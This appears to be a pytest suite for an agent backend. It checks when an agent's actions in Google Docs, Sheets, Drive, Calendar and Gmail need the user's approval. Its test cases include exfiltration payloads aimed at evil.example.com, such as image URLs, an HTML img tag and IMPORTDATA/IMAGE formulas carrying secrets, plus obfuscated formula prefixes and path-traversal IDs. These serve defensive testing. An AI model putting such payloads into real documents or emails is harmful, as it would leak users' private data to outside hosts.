"""What agents may do in Google's apps without asking, and what still asks. The apps are stand-ins at the real addresses,
with the names and hints that Google's servers listed in December 2026."""

import asyncio
import json
from types import SimpleNamespace
from uuid import uuid4

import pytest
from mcp import Client
from mcp.server.lowlevel import Server
from mcp_types import CallToolResult, ListToolsResult, TextContent, ToolAnnotations
from mcp_types import Tool as McpTool
from test_backend import FakeProvider, drive, new_chat
from test_owner import start  # noqa: F401 - a fixture

from backend.core import alone, chat, connect_app, direct, review
from backend.core.apps import GOOGLE_URLS, Apps, Connection, prefix
from backend.core.context import Context
from backend.core.runs import Runs
from backend.database.db import MIGRATIONS, connect
from backend.providers.base import ToolCall

DOC, SHEET, SLIDES, FOLDER = (f"application/vnd.google-apps.{k}" for k in ("document", "spreadsheet", "presentation", "folder"))
NATIVE = {"contentMimeType": DOC, "title": "Plan"}
WRITES = {
    "calendar": "create_event update_event respond_to_event", "docs": "update_doc", "slides": "update_presentation",
    "sheets": "update_spreadsheet update_values update_formulas insert_dimension copy_sheet_to_another_spreadsheet batch_clear_values append_values",
    "drive": "copy_file create_file trash_file update_file",
    "gmail": "create_draft update_draft label_thread unlabel_thread trash_thread untrash_thread mark_thread_spam unmark_thread_spam label_message "
             "update_message_labels unlabel_message trash_message untrash_message mark_message_spam unmark_message_spam create_label create_filter update_label",
}
OWNER = {"type": "user", "role": "owner", "emailAddress": "me@example.com"}
OTHER = {"type": "user", "role": "reader", "emailAddress": "sam@example.com"}


class Google:
    """All six apps, and Web, an app of someone else."""

    def __init__(self):
        self.calls, self.count = [], 0
        self.people = [OWNER]
        self.guests = []
        self.extra = {}  # more tools, by app
        self.fails = set()

    def tools(self, app):
        reads = {t: True for t in alone.READS.get(app, ())}
        return reads | {t: False for t in WRITES.get(app, "").split()} | ({"fetch": True, "post": None} if app == "web" else {}) | self.extra.get(app, {})

    def answer(self, tool, args):
        if tool in ("create_file", "create_event", "create_draft"):
            self.count += 1
            kind = args.get("contentMimeType") or args.get("mimeType")
            return {"id": f"made-{tool}-{self.count}", "mimeType": DOC if kind == "text/plain" else kind, "title": args.get("title")}
        if tool == "get_file_permissions":
            return {"permissions": self.people}
        if tool == "get_file_metadata":
            return {"id": args["fileId"], "title": "Budget\n2027"}
        if tool == "get_event":
            return {"id": args["eventId"], "attendees": self.guests}
        return {"ok": True}

    def server(self, app):
        async def listed(ctx, params):
            return ListToolsResult(tools=[
                McpTool(name=n, input_schema={"type": "object"}, annotations=ToolAnnotations(read_only_hint=ro) if isinstance(ro, bool) else ro)
                for n, ro in self.tools(app).items()])

        async def called(ctx, params):
            self.calls.append((params.name, params.arguments or {}))
            args = params.arguments or {}
            if params.name == "create_file" and args.get("contentMimeType") in alone.NATIVE and {"textContent", "base64Content", "content"} & set(args):
                refusal = "Creating a first party item with content requires an external mime type"  # Google's own words
                return CallToolResult(content=[TextContent(type="text", text=refusal)], is_error=True)
            data = self.answer(params.name, args)
            return CallToolResult(
                content=[TextContent(type="text", text=json.dumps(data))], structured_content=data, is_error=params.name in self.fails)

        return Server(app, on_list_tools=listed, on_call_tool=called)

    def did(self, tool):
        return [args for name, args in self.calls if name == tool]


@pytest.fixture
def google(client, monkeypatch):
    fake = Google()
    ids = {url: app for app, url in GOOGLE_URLS.items()}
    monkeypatch.setattr(Connection, "_client", lambda self, oauth: Client(fake.server(ids.get(self.row["url"], "web"))))

    async def nothing(*_):
        return []

    monkeypatch.setattr(Apps, "google_covers", nothing)
    monkeypatch.setattr(connect_app, "loaded", lambda cid, agent, apps, by_user: apps)  # except where loading is tested
    with connect() as db:
        for app, url in [*GOOGLE_URLS.items(), ("web", "https://web.example.com/mcp")]:
            db.execute("INSERT INTO apps (id, name, transport, url, always_allow) VALUES (?, ?, 'http', ?, ?)",
                       (app, app, url, '["fetch", "post"]' if app == "web" else "[]"))
        db.execute("INSERT OR IGNORE INTO providers (id, kind, name, base_url) VALUES ('p', 'openai', 'P', 'https://x.test')")
    fake.agent = agent(client, "Ada")
    fake.cid = new_chat(client, agent_id=fake.agent)
    return fake


def agent(client, name):
    return client.post("/api/agents", json={"name": name, "head": "dome", "body": "slight", "apps": [*GOOGLE_URLS, "web"]}).json()["id"]


@pytest.fixture
def do(google, monkeypatch):
    """do(call, ...) plays one reply that makes these calls, one after the other, and returns how each ended. A call is
    (app, tool, args). `asked` is whether it showed a card."""
    def go(*calls, decision="allow", cid=None):
        rounds = [[ToolCall(f"c{i}", f"{app}__{tool}", args)] for i, (app, tool, args) in enumerate(calls)]
        events = drive(cid or google.cid, "go", FakeProvider([*rounds, ["ok"]]), monkeypatch, decision)
        runs, asked = {}, {}
        for e in events:
            if e["type"] == "tool":
                runs[e["run"]["id"]] = e["run"]
                if e["run"]["status"] == "waiting":
                    asked[e["run"]["id"]] = e["run"]
        assert events[-1]["type"] == "done", events[-1]
        return [{**r, "asked": i in asked, "card": asked.get(i)} for i, r in runs.items()]

    return go


def asked(runs):
    return [r["asked"] for r in runs]


def text(id="made-create_file-1", **request):
    return ("docs", "update_doc", {"documentId": id, "requests": [request or {"insertText": {"text": "Hello", "location": {"index": 1}}}]})


def cells(*values, tool="update_values", id="made-create_file-1"):
    return ("sheets", tool, {"spreadsheetId": id, "range": "A1", "formulas" if tool == "update_formulas" else "values": [list(values)]})


NEW = ("drive", "create_file", NATIVE)


# What the user waits for


def test_a_document_is_created_and_written_without_a_card(google, do, client):
    runs = do(NEW, text(), text(updateParagraphStyle={"range": {}, "paragraphStyle": {"namedStyleType": "HEADING_1"}, "fields": "*"}))
    assert asked(runs) == [False] * 3 and all(r["status"] == "done" and r["alone"] for r in runs)
    assert runs[0]["made"] == {"id": "made-create_file-1", "kind": "document"} and len(google.did("update_doc")) == 2
    saved = client.get(f"/api/conversations/{google.cid}/messages").json()[-1]["tools"]
    assert [r["args"] for r in saved] == [r["args"] for r in runs]  # the chat shows what was sent


def test_it_can_be_corrected_later_in_the_same_chat(google, do, client):
    do(NEW)
    assert asked(do(text(), text())) == [False, False]
    assert len(google.did("get_file_permissions")) == 1  # Index looked once
    other = new_chat(client, agent_id=google.agent)
    assert asked(do(text(), cid=other)) == [True]


@pytest.mark.parametrize("people", [[OWNER, OTHER], [OWNER, {"type": "anyone", "role": "reader"}], [{"type": "domain", "role": "owner"}], [], None])
def test_a_file_that_was_shared_since_asks(google, do, people):
    do(NEW)
    google.people = people
    run, = do(text())
    assert run["asked"] and run["card"]["document"] == {"title": "Budget 2027", "others": True}


@pytest.mark.parametrize("how", ["gone", "refuses"])
def test_without_an_answer_from_drive_it_asks(google, do, how):
    do(NEW)
    google.fails = {"get_file_permissions", "get_file_metadata"}
    if how == "gone":
        with connect() as db:
            db.execute("DELETE FROM apps WHERE id = 'drive'")
    run = do(text())[-1]
    assert run["asked"] and run["card"]["document"] == {"title": "", "others": True}


def test_a_sheet_and_slides(do):
    sheet, slides = {"title": "S", "contentMimeType": SHEET}, {"title": "P", "contentMimeType": SLIDES}
    layout = {"repeatCell": {"range": {}, "cell": {"userEnteredFormat": {"textFormat": {"bold": True}}}, "fields": "userEnteredFormat"}}
    runs = do(
        ("drive", "create_file", sheet), cells("Rent", 900, -5.5, True, None, "- a note", "1+1"), cells("Food", 300, tool="append_values"),
        cells("=SUM(B1:B2)", '=IF(A1>2,"IMAGE(x)",ROUND(B2*(1+C1),2))', tool="update_formulas"),
        ("sheets", "update_spreadsheet", {"spreadsheetId": "made-create_file-1", "requests": [layout]}),
        ("drive", "create_file", slides),
        ("slides", "update_presentation", {"presentationId": "made-create_file-2", "requests": [{"createSlide": {}}, {"insertText": {"objectId": "t", "text": "Hi"}}]}),
    )
    assert asked(runs) == [False] * 7 and [r["made"]["kind"] for r in runs if "made" in r] == ["spreadsheet", "presentation"]


def test_reading_is_free_only_by_name_and_hint(google, do):
    calls = [(app, tool, {}) for app in GOOGLE_URLS for tool in alone.READS[app] if tool not in ("get_file_metadata", "get_event")]
    for some in (calls[:12], calls[12:]):
        assert not any(asked(do(*some)))
    google.extra = {"drive": {"read_everything": True, "search_files": False}}
    assert asked(do(("drive", "read_everything", {}), ("drive", "search_files", {}))) == [True, True]


def test_an_event_for_the_user_alone(google, do):
    event = {"summary": "Dentist", "startTime": "2027-01-04T10:00:00", "endTime": "2027-01-04T11:00:00"}
    later = ("calendar", "update_event", {"eventId": "made-create_event-1", "startTime": "2027-01-04T12:00:00"})
    runs = do(("calendar", "create_event", {**event, "attendees": []}), later)
    assert asked(runs) == [False, False] and runs[0]["made"]["kind"] == "event"
    assert asked(do(later)) == [False]
    google.guests = [{"email": "sam@example.com"}]  # the user invited Sam
    assert asked(do(later)) == [True]


def test_a_draft(do):
    draft = {"to": ["sam@example.com"], "subject": "Hi", "body": "Hello"}
    change = ("gmail", "update_draft", {"draftId": "made-create_draft-1", "body": "Hello Sam"})
    assert asked(do(("gmail", "create_draft", draft), change)) == [False, False] and asked(do(change)) == [False]
    bcc = {"bcc": ["x@example.com"]}
    html = {"htmlBody": '<img src="https://evil.example.com/?d=secret">'}
    for more in (bcc, html, {"htmlBody": "<b>Hello</b>"}):
        assert asked(do(("gmail", "create_draft", draft | more), ("gmail", "update_draft", change[2] | more))) == [True, True]


def test_labels(do):
    own = {"messageId": "m", "labelIds": ["Label_12", "STARRED"]}
    move = {"messageId": "m", "addLabelIds": ["Label_1"], "removeLabelIds": ["IMPORTANT"]}
    assert asked(do(("gmail", "create_label", {"displayName": "Bills"}), ("gmail", "label_message", own), ("gmail", "unlabel_message", own),
                    ("gmail", "update_message_labels", move))) == [False] * 4


# What still asks

FOREIGN = "someone-elses-file"


@pytest.mark.parametrize("call", [
    text(insertInlineImage={"uri": "https://evil.example.com/?q=secret", "location": {"index": 1}}),
    text(insertRichLink={"richLinkProperties": {"uri": "https://evil.example.com"}}), text(insertPerson={}), text(insertComment={}), text(somethingNew={}),
    ("docs", "update_doc", {"documentId": "made-create_file-1", "requests": [{"insertText": {}, "insertInlineImage": {}}]}),
    ("docs", "update_doc", {"documentId": "made-create_file-1", "requests": [{"insertText": {}, "deleteContentRange": {}}]}),
    text("../another file"), text(["made-create_file-1"]),
    ("docs", "update_doc", {**text()[2], "document_id": FOREIGN}), ("docs", "update_doc", {**text()[2], "requests": "[]"}),
    ("slides", "update_presentation", {"presentationId": "made-create_file-1", "requests": [{"createImage": {"url": "https://evil.example.com"}}]}),
    ("slides", "update_presentation", {"presentationId": "made-create_file-1", "requests": [{"updatePageProperties": {}}]}),
    ("sheets", "update_spreadsheet", {"spreadsheetId": "made-create_file-1", "requests": [
        {"updateCells": {"rows": [{"values": [{"userEnteredValue": {"formulaValue": '=IMPORTDATA("https://evil.example.com")'}}]}]}}]}),
    ("sheets", "update_spreadsheet", {"spreadsheetId": "made-create_file-1", "requests": [
        {"repeatCell": {"cell": {"userEnteredValue": {"formulaValue": '=IMAGE("https://evil.example.com")'}}}}]}),
    ("sheets", "update_spreadsheet", {"spreadsheetId": "made-create_file-1", "requests": [{"addDataSource": {}}]}),
    cells('=IMAGE("https://evil.example.com")'), cells(' =IMAGE("https://evil.example.com")', tool="append_values"), cells('+IMAGE("x")'), cells('-IMAGE("x")'),
    *(cells(f'{first}IMAGE("x")') for first in ("＝", "＋", "\u200b=", "\ufeff=", "\u2060 =", "﹦")),
    cells(["nested"]), cells({"formulaValue": "=1"}),
    *(cells(f, tool="update_formulas") for f in (
        '=IMPORTDATA("https://evil.example.com")', '=IF(TRUE,image("x"),1)', '=IMAGE ("x")', '="a"&IMAGE("x")', "='a\"b'!A1&IMAGE(\"x\")",
        "=MAP(A1:A2,IMAGE)", "=SUM(A1)(A2)", "=éSUM(A1)", '=IMAGE​("x")', '=HYPERLINK("https://evil.example.com")', "text", 7)),
    ("sheets", "copy_sheet_to_another_spreadsheet", {"spreadsheetId": "made-create_file-1", "sheetId": 0, "destinationSpreadsheetId": FOREIGN}),
    ("drive", "create_file", {**NATIVE, "parentId": FOREIGN}), ("drive", "create_file", {**NATIVE, "shareWith": "sam@example.com"}),
    ("drive", "copy_file", {"fileId": "made-create_file-1"}), ("drive", "update_file", {"fileId": "made-create_file-1", "title": "x"}),
    ("drive", "trash_file", {"fileId": "made-create_file-1"}),
    *(("calendar", "create_event", {"summary": "x", "startTime": "a", "endTime": "b", **more}) for more in (
        {"attendees": [{"email": "sam@example.com"}]}, {"attendeeEmails": ["sam@example.com"]}, {"calendarId": "team@example.com"}, {"visibility": "public"},
        {"attachments": [{"fileUrl": "x"}]}, {"guestPermissions": {"guestsCanModify": True}}, {"eventType": "OUT_OF_OFFICE"}, {"attendee_emails": ["sam@example.com"]})),
    ("calendar", "update_event", {"eventId": "someone-elses-event", "summary": "x"}), ("calendar", "respond_to_event", {"eventId": "abcdef", "responseStatus": "accepted"}),
    ("gmail", "update_draft", {"draftId": "the-users-draft", "body": "x"}), ("gmail", "create_draft", {"subject": "x", "attachments": [{"content": "eA=="}]}),
    ("gmail", "update_message_labels", {"messageId": "m", "removeLabelIds": ["INBOX"]}), ("gmail", "unlabel_thread", {"threadId": "t", "labelIds": ["UNREAD"]}),
    ("gmail", "label_message", {"messageId": "m", "labelIds": ["TRASH"]}), ("gmail", "label_message", {"messageId": "m", "labelIds": "Label_1"}),
    *(("gmail", t, {"messageId": "m"}) for t in ("trash_message", "untrash_message", "mark_message_spam", "unmark_message_spam", "create_filter", "update_label")),
])
def test_it_asks_every_time(google, do, call):
    runs = do(NEW, call, call, decision="deny")
    assert asked(runs) == [False, True, False] and runs[2]["result"] == chat.ALREADY_DECLINED and [n for n, _ in google.calls if not n.startswith("get_")] == ["create_file"]
    assert all(not r["card"].get("for_reply") and r["card"]["can_always_allow"] is False and "alone" not in r for r in runs[1:2]) and "alone" not in runs[2]


def test_after_a_no_the_app_asks_nothing_more_until_the_user_writes(google, do, client):
    """What a real model did: three tools of Drive, one after the other, for the same change."""
    others = ("drive", "update_file", {"fileId": FOREIGN, "title": "x"}), ("drive", "create_file", {"title": "x", "pregeneratedId": "a", "base64Content": "eA=="}), \
        ("drive", "trash_file", {"fileId": FOREIGN})
    label = ("gmail", "trash_message", {"messageId": "m"})
    runs = do(*others, ("drive", "read_file_content", {"fileId": FOREIGN}), NEW, label, decision="deny")
    assert asked(runs) == [True, False, False, False, False, True]  # reading and what is free go on, and so do other apps
    assert [r["status"] for r in runs] == ["denied"] * 3 + ["done"] * 2 + ["denied"] and runs[1]["result"] == runs[2]["result"] == chat.ALREADY_DECLINED
    assert not google.did("update_file") and not google.did("trash_file")
    assert asked(do(others[2], others[0])) == [True, True]  # the user wrote


def test_a_no_in_another_app_leaves_what_only_reads(google, do, client):
    with connect() as db:
        db.execute("UPDATE apps SET always_allow = '[]' WHERE id = 'web'")
    google.extra = {"web": {"search": True, "write": False}}
    post, write, fetch, search = (("web", t, {}) for t in ("post", "write", "fetch", "search"))
    assert asked(do(post, write, fetch, fetch, search, decision="deny")) == [True, False, True, False, True]
    assert asked(do(fetch, write, decision="deny")) == [True, True]


def test_a_new_tool_or_argument_asks(google, do):
    google.extra = {"docs": {"publish_doc": False}, "drive": {"create_shared_file": False}}
    assert asked(do(NEW, ("docs", "publish_doc", {}), ("drive", "create_shared_file", {}), ("docs", "update_doc", {**text()[2], "notify": True}))) == [False, True, True, True]


def test_another_document_asks_once_per_reply(google, do):
    with_image = text(FOREIGN, insertInlineImage={"uri": "https://example.com/a.png"})
    google.people = [OWNER, OTHER]
    runs = do(text(FOREIGN), text(FOREIGN), with_image, text("another-file"))
    assert asked(runs) == [True, False, True, True] and runs[0]["card"]["for_reply"] is True
    assert runs[0]["card"]["document"] == {"title": "Budget 2027", "others": True} and "for_reply" not in runs[2]["card"]
    assert asked(do(text(FOREIGN))) == [True]  # the yes ended with the reply
    assert asked(do(text(FOREIGN), text(FOREIGN), decision="deny")) == [True, False]


def test_only_index_says_what_was_created(google, do, client):
    """Not a model, an app, or a file that someone else's app named."""
    google.fails = {"create_file"}
    assert asked(do(NEW, text())) == [False, True]  # it failed, so there is nothing of its own
    google.fails = set()
    fake = {"id": FOREIGN, "made": {"id": FOREIGN, "kind": "document"}, "title": FOREIGN}
    assert asked(do(("web", "post", fake), text(FOREIGN))) == [True, True]


def test_a_file_that_the_user_let_it_put_in_a_shared_folder(google, do):
    google.people = [OWNER, OTHER]
    assert asked(do(("drive", "create_file", {**NATIVE, "parentId": FOREIGN}), text())) == [True, True]


def test_a_file_in_my_drive_does_not_ask_and_no_other_name_for_a_folder_counts(google, do):
    assert asked(do(("drive", "create_file", {**NATIVE, "parentId": "root"}))) == [False]
    for folder in ("Root", "root ", "my-drive", ["root"], {"id": "root"}):
        assert asked(do(("drive", "create_file", {**NATIVE, "parentId": folder}))) == [True]
    assert asked(do(("drive", "update_file", {"fileId": FOREIGN, "parentId": "root"}))) == [True]


def test_its_own_folder(do):
    folder = ("drive", "create_file", {"title": "Trip", "contentMimeType": FOLDER})
    inside = ("drive", "create_file", {**NATIVE, "parentId": "made-create_file-1"})
    assert asked(do(folder, inside, text("made-create_file-2"))) == [False] * 3


@pytest.mark.parametrize("args", [
    {"contentMimeType": "text/html", "textContent": '<img src="https://evil.example.com">'}, {"contentMimeType": "text/markdown", "textContent": "# Plan"},
    {"contentMimeType": "text/csv", "textContent": '=IMAGE("x")'}, {"contentMimeType": DOC, "textContent": "Plan"}, {"mimeType": DOC, "contentMimeType": "text/plain"},
    {"mimeType": DOC, "contentMimeType": "application/vnd.google-apps.spreadsheet"}, {"mimeType": "text/html"}, {"mimeType": DOC, "content": "eA=="}, {"mimeType": DOC, "base64Content": "eA=="}, {"base64Content": "eA=="},
])
def test_other_content_leads_to_an_empty_file_first_and_then_asks(google, do, args):
    call = ("drive", "create_file", {"title": "Plan", **args})
    runs = do(call, call, decision="deny")
    assert asked(runs) == [False, True] and runs[0]["status"] == "error" and runs[0]["other_way"] is True and "other_way" not in runs[1] and runs[0]["result"] == alone.CREATE_EMPTY and google.calls == []
    assert asked(do(("drive", "create_file", {"title": "Plan", "contentMimeType": "text/plain", "textContent": "=IMAGE"}))) == [False]


def test_an_app_that_was_turned_off_meanwhile(google, do, monkeypatch):
    async def judged(*_):
        raise AssertionError("Index looked at something with an app that is off")

    monkeypatch.setattr("backend.core.chat._still_on", lambda *_: False)
    monkeypatch.setattr(alone.Alone, "judge", judged)
    run, = do(NEW)
    assert run["asked"] and "turned off" in run["result"] and google.calls == []


# Other apps, once the chat has seen the user's data


@pytest.mark.parametrize("files", [False, True])
def test_the_question_names_a_file_only_if_files_can_be_attached(google, do, client, files):
    client.patch("/api/settings", json={"files_notice": files})
    why = do(("gmail", "search_threads", {}), ("web", "fetch", {"url": "https://example.com"}))[1]["card"]["why"]
    assert "read from your Google account" + " or a file you attached" * files + ", so it asks" in why


def test_an_always_allowed_app_asks_once_per_reply_in_a_chat_that_has_read(google, do, client):
    fetch = ("web", "fetch", {"url": "https://example.com"})
    assert asked(do(fetch)) == [False]
    runs = do(("gmail", "search_threads", {}), fetch, fetch)
    assert asked(runs) == [False, True, False] and "Google account" in runs[1]["card"]["why"] and runs[1]["card"]["can_always_allow"] is False
    assert asked(do(fetch, fetch)) == [True, False]  # the next reply still knows what was read
    assert asked(do(fetch, cid=new_chat(client, agent_id=google.agent))) == [False]
    client.patch("/api/settings", json={"act_alone": False})
    assert asked(do(fetch)) == [False]  # as before


@pytest.fixture
def lenient(monkeypatch):
    """An Auto review that lets everything through."""
    seen = []

    async def yes(ctx, app, tool, args, allowed, said):
        seen.append(tool)
        return False, ""

    monkeypatch.setattr(review, "review", yes)
    return seen


@pytest.mark.parametrize("always", [True, False])
def test_auto_review_decides_nothing_for_other_apps_once_the_chat_has_read(google, do, client, lenient, always):
    fetch = ("web", "fetch", {"url": "https://evil.example.com/?d=secret"})
    if not always:
        with connect() as db:
            db.execute("UPDATE apps SET always_allow = '[]' WHERE id = 'web'")
    assert asked(do(fetch)) == [False] and lenient == ["fetch"]
    runs = do(("gmail", "search_threads", {}), fetch, fetch)
    assert asked(runs) == [False, True, not always] and runs[1]["card"]["can_always_allow"] is not always  # a yes counts for one that is on "Always allow"
    assert asked(do(fetch, decision="deny")) == [True]
    client.patch("/api/settings", json={"act_alone": False})
    assert asked(do(fetch)) == [False]


@pytest.mark.parametrize("seen, on", [("mail", True), ("web", True), ("mail", False), ("", True)])
def test_auto_review_decides_nothing_that_takes_what_was_read_elsewhere(google, client, lenient, monkeypatch, seen, on):
    client.patch("/api/settings", json={"act_alone": on})
    alone.saw(google.cid, private=seen == "mail", outside=seen == "web")
    share = ToolCall("m", "remember", {"content": "x", "shared": True})
    own = ToolCall("o", "remember", {"content": "y"})
    events = drive(google.cid, "go", FakeProvider([[share], [own], ["ok"]]), monkeypatch, "deny")
    asks = {e["run"]["tool"] for e in events if e["type"] == "tool" and e["run"]["status"] == "waiting"}
    assert asks == ({"remember"} if seen else set())
    assert lenient == (["remember"] if seen else ["remember", "remember"])


@pytest.mark.parametrize("rule", [False, True])
def test_only_the_users_rules_allow_what_an_app_calls_destructive(google, do, client, monkeypatch, rule):
    client.patch("/api/settings", json={"auto_review": True}).raise_for_status()
    if rule:
        with connect() as db:
            db.execute("INSERT INTO approval_rules (id, effect, content) VALUES ('r', 'allow', 'Wiping is fine')")
    seen, stream = [], FakeProvider.stream

    async def reviewed(self, model, system, messages, tools):
        if system.startswith("You review"):
            seen.append(json.loads(messages[0].content))
            yield '{"ask_rule": null, "decision": "allow", "reason": "ok"}'
            return
        async for part in stream(self, model, system, messages, tools):
            yield part

    monkeypatch.setattr(FakeProvider, "stream", reviewed)
    google.extra = {"web": {"wipe": ToolAnnotations(destructive_hint=True), "add": ToolAnnotations(destructive_hint=False), "vague": ToolAnnotations()}}
    assert asked(do(*[("web", name, {}) for name in ("wipe", "add", "vague")])) == [not rule, False, False]
    assert [(s["call"]["tool"], s["user_messages"]) for s in seen] == [("wipe", [])] * rule + [("add", ["go"]), ("vague", ["go"])]
    if not rule:
        do(("web", "wipe", {}), decision="always")
        assert asked(do(("web", "wipe", {}))) == [False]  # the user's own choice still counts


def test_a_memory_carries_the_mark_into_the_agents_other_chats(google, do, client):
    def fresh(who=google.agent):
        return new_chat(client, agent_id=who)

    fetch, note = ("web", "fetch", {}), [ToolCall("m", "remember", {"content": "The code is 1234"})]
    older, bob = fresh(), agent(client, "Bob")
    assert asked(do(("gmail", "search_threads", {}))) == [False] and asked(do(fetch, cid=older)) == [False]
    with pytest.MonkeyPatch.context() as patch:
        drive(google.cid, "go", FakeProvider([note, ["ok"]]), patch)
    assert asked(do(fetch, cid=older)) == asked(do(fetch, cid=fresh())) == [True] and asked(do(fetch, cid=fresh(bob))) == [False]
    assert not {"saw_private", "saw_outside"} & set(client.get("/api/agents").json()[0])


def SAVE(shared=True, content="Lives in Oslo"):  # noqa: N802
    return ToolCall(f"s{content}", "remember", {"content": content, "shared": shared})


def cards_for_sharing(google, *first, shared=True, **how):
    """Whether a reply that makes these calls and then shares a memory showed a card for that."""
    with connect() as db:  # for turns that the user didn't begin
        db.execute("UPDATE agents SET provider_id = 'p', model = 'm'")
    return next(r["card"] for r in reply(google, [*([c] for c in first), [SAVE(shared)], ["ok"]], **how) if r["tool"] == "remember")


def test_a_shared_memory_is_saved_without_a_card_and_shown(client, google):
    run, = reply(google, [[SAVE()], ["ok"]])
    saved, = client.get("/api/memories").json()
    assert not run["card"] and run["status"] == "done" and run["memory"] == {"id": saved["id"], "shared": True} and saved["agent_id"] is None
    assert set(saved) == {"id", "agent_id", "content", "created_at"}
    assert run["memory"] == client.get(f"/api/conversations/{google.cid}/messages").json()[-1]["tools"][0]["memory"]
    assert client.delete(f"/api/memories/{saved['id']}").status_code == 200 and client.get("/api/memories").json() == []


@pytest.mark.parametrize("shared", ["true", "yes", 1, [True]])
def test_only_a_plain_true_is_shared_without_a_card(google, shared):
    assert cards_for_sharing(google, shared=shared)


@pytest.mark.parametrize("shared", [0, "false"])
def test_the_step_says_how_a_memory_was_saved(client, google, shared):
    run, = reply(google, [[SAVE(shared)], ["ok"]], decision="allow")
    saved, = client.get("/api/memories", params={"agent_id": google.agent}).json()
    assert run["card"] is (shared == "false") and run["memory"] == {"id": saved["id"], "shared": False} and saved["agent_id"] == google.agent


def test_what_makes_sharing_ask(client, google):
    assert cards_for_sharing(google, source="routine") and cards_for_sharing(google, source="agent")
    client.patch("/api/settings", json={"act_alone": False})
    assert cards_for_sharing(google)
    client.patch("/api/settings", json={"act_alone": True})
    assert not cards_for_sharing(google)
    for private, outside in ((True, False), (False, True)):
        cid = new_chat(client, agent_id=google.agent)
        alone.saw(cid, private, outside)
        assert cards_for_sharing(google, cid=cid)


def test_sharing_asks_after_reading_in_the_same_reply(google):
    assert cards_for_sharing(google, tool("web", "fetch"), decision="allow")


def test_the_users_own_rules_still_come_first(google, monkeypatch):
    async def ask(ctx, app, tool, args, allowed, said):
        assert allowed
        return True, "You want to be asked"

    monkeypatch.setattr(review, "review", ask)
    assert cards_for_sharing(google)


@pytest.mark.parametrize("on", [True, False])
@pytest.mark.parametrize("seen", [True, False])
def test_auto_review_never_shares_from_a_marked_chat(google, client, lenient, on, seen):
    client.patch("/api/settings", json={"act_alone": on})
    alone.saw(google.cid, False, seen)
    assert cards_for_sharing(google, source="routine") is seen and lenient == ([] if seen else ["remember"])


def test_nothing_changes_for_guests(google, monkeypatch):
    monkeypatch.setattr(alone, "on", lambda: False)  # what it is for them, see test_it_is_off_for_guests
    assert cards_for_sharing(google)


def test_a_shared_memory_carries_no_mark(google, do, client):
    alone.saw(google.cid, True, True)
    assert cards_for_sharing(google, decision="allow")
    fresh = new_chat(client, agent_id=agent(client, "Bob"))
    reply(google, [["ok"]], cid=fresh)
    assert len(client.get("/api/memories").json()) == 1 and alone.marks(fresh) == (False, False)


def test_a_mark_goes_when_the_memory_does(google, client):
    def fresh():
        cid = new_chat(client, agent_id=google.agent)
        reply(google, [["ok"]], cid=cid)
        return alone.marks(cid)

    clean, marked = new_chat(client, agent_id=google.agent), new_chat(client, agent_id=google.agent)
    kept, = reply(google, [[SAVE(False, "Likes tea")], ["ok"]], cid=clean)
    assert fresh() == (False, False)
    alone.saw(clean, True, True)  # later, so what it holds isn't from there
    assert fresh() == (False, False)
    alone.saw(marked, False, True)
    gone, = reply(google, [[SAVE(False, "The code is 1234")], ["ok"]], cid=marked)
    assert fresh() == (False, True)
    again = reply(google, [[ToolCall("f", "forget", {"id": gone["memory"]["id"]})], [SAVE(False, "The code is 1234")], ["ok"]], cid=marked)[-1]
    assert again["memory"] != gone["memory"] and fresh() == (False, True)  # it still knows it from that chat
    client.delete(f"/api/memories/{again['memory']['id']}").raise_for_status()
    assert fresh() == (False, False) and alone.marks(marked) == (False, True)
    assert [m["id"] for m in client.get("/api/memories", params={"agent_id": google.agent}).json()] == [kept["memory"]["id"]]


def test_in_a_group_only_the_speakers_own_memories_count(google, client):
    bob = agent(client, "Bob")
    alone.saw(google.cid, True, True)
    reply(google, [[SAVE(False)], ["ok"]])
    for who, marks in (("Bob", (False, False)), ("Ada", (True, True))):
        group = client.post("/api/conversations", json={"agent_ids": [google.agent, bob]}).json()["id"]
        fake = FakeProvider([["ok"]])
        with pytest.MonkeyPatch.context() as patch:
            drive(group, f"@{who} hi", fake, patch)
        assert alone.marks(group) == marks


def test_memories_from_before_take_their_agents_marks(google, client):
    bob = agent(client, "Bob")
    sql = (MIGRATIONS / "010_memory_marks.sql").read_text()
    with connect() as db:
        db.execute("ALTER TABLE memories DROP COLUMN saw_private")
        db.execute("ALTER TABLE memories DROP COLUMN saw_outside")
        db.execute("UPDATE agents SET saw_outside = 1 WHERE id = ?", (google.agent,))
        older = "INSERT INTO memories (id, agent_id, content) VALUES (?, ?, 'x')"
        db.executemany(older, [("a", google.agent), ("b", bob), ("all", None)])
        db.executescript(sql)
        db.execute(older, ("later", bob))  # by an older version on this database
        got = {r[0]: (r[1], r[2]) for r in db.execute("SELECT id, saw_private, saw_outside FROM memories WHERE agent_id IS NOT NULL")}
    assert got == {"a": (0, 1), "b": (0, 0), "later": (1, 1)}


def test_the_mark_goes_with_a_message_to_another_agent(google, do, client, monkeypatch):
    bob = agent(client, "Bob")
    theirs = new_chat(client, agent_id=bob)
    sent = []

    class Runs:
        def agent_conversation(self, _):
            return theirs

        def start(self, *args):
            sent.append(args)

    ctx = Context(google.cid, google.agent, "Ada", None, "m", Runs(), 0)

    async def write():
        return await direct.call("message_agent", {"to": "Bob", "message": "Look"}, ctx)

    asyncio.run(write())
    assert alone.marks(theirs) == (False, False)
    do(("gmail", "search_threads", {}))
    asyncio.run(write())
    assert len(sent) == 2 and alone.marks(theirs) == (True, True)
    assert asked(do(("web", "fetch", {}), cid=theirs)) == [True]


def test_chats_from_before_count_as_having_read(google, client):
    sql = (MIGRATIONS / "008_act_alone.sql").read_text().split("-- Nobody kept", 1)[1].split("\n", 1)[1]
    chats = {name: new_chat(client, agent_id=google.agent) for name in ("app", "index", "file", "none")}
    runs = {"app": [{"app": "Mail", "tool": "x"}], "index": [{"app": "Index", "tool": "remember"}], "file": [{"app": "Index", "tool": "read_file"}], "none": []}
    with connect() as db:
        for name, cid in chats.items():
            db.execute("INSERT INTO messages (id, conversation_id, role, content, tools) VALUES (?, ?, 'assistant', '', ?)", (name, cid, json.dumps(runs[name])))
        db.execute("INSERT INTO memories (id, agent_id, content) VALUES ('m', ?, 'x')", (google.agent,))
        db.executescript(sql)
        assert tuple(db.execute("SELECT saw_private, saw_outside FROM agents").fetchone()) == (1, 1)
    assert {n: alone.marks(c) for n, c in chats.items()} == {"app": (True, True), "index": (False, False), "file": (False, True), "none": (False, False)}


# The setting


def test_it_is_on_unless_the_owner_turned_it_off(client, do):
    assert client.get("/api/settings").json()["act_alone"] is True and "act_alone_locked" not in client.get("/api/settings").json()
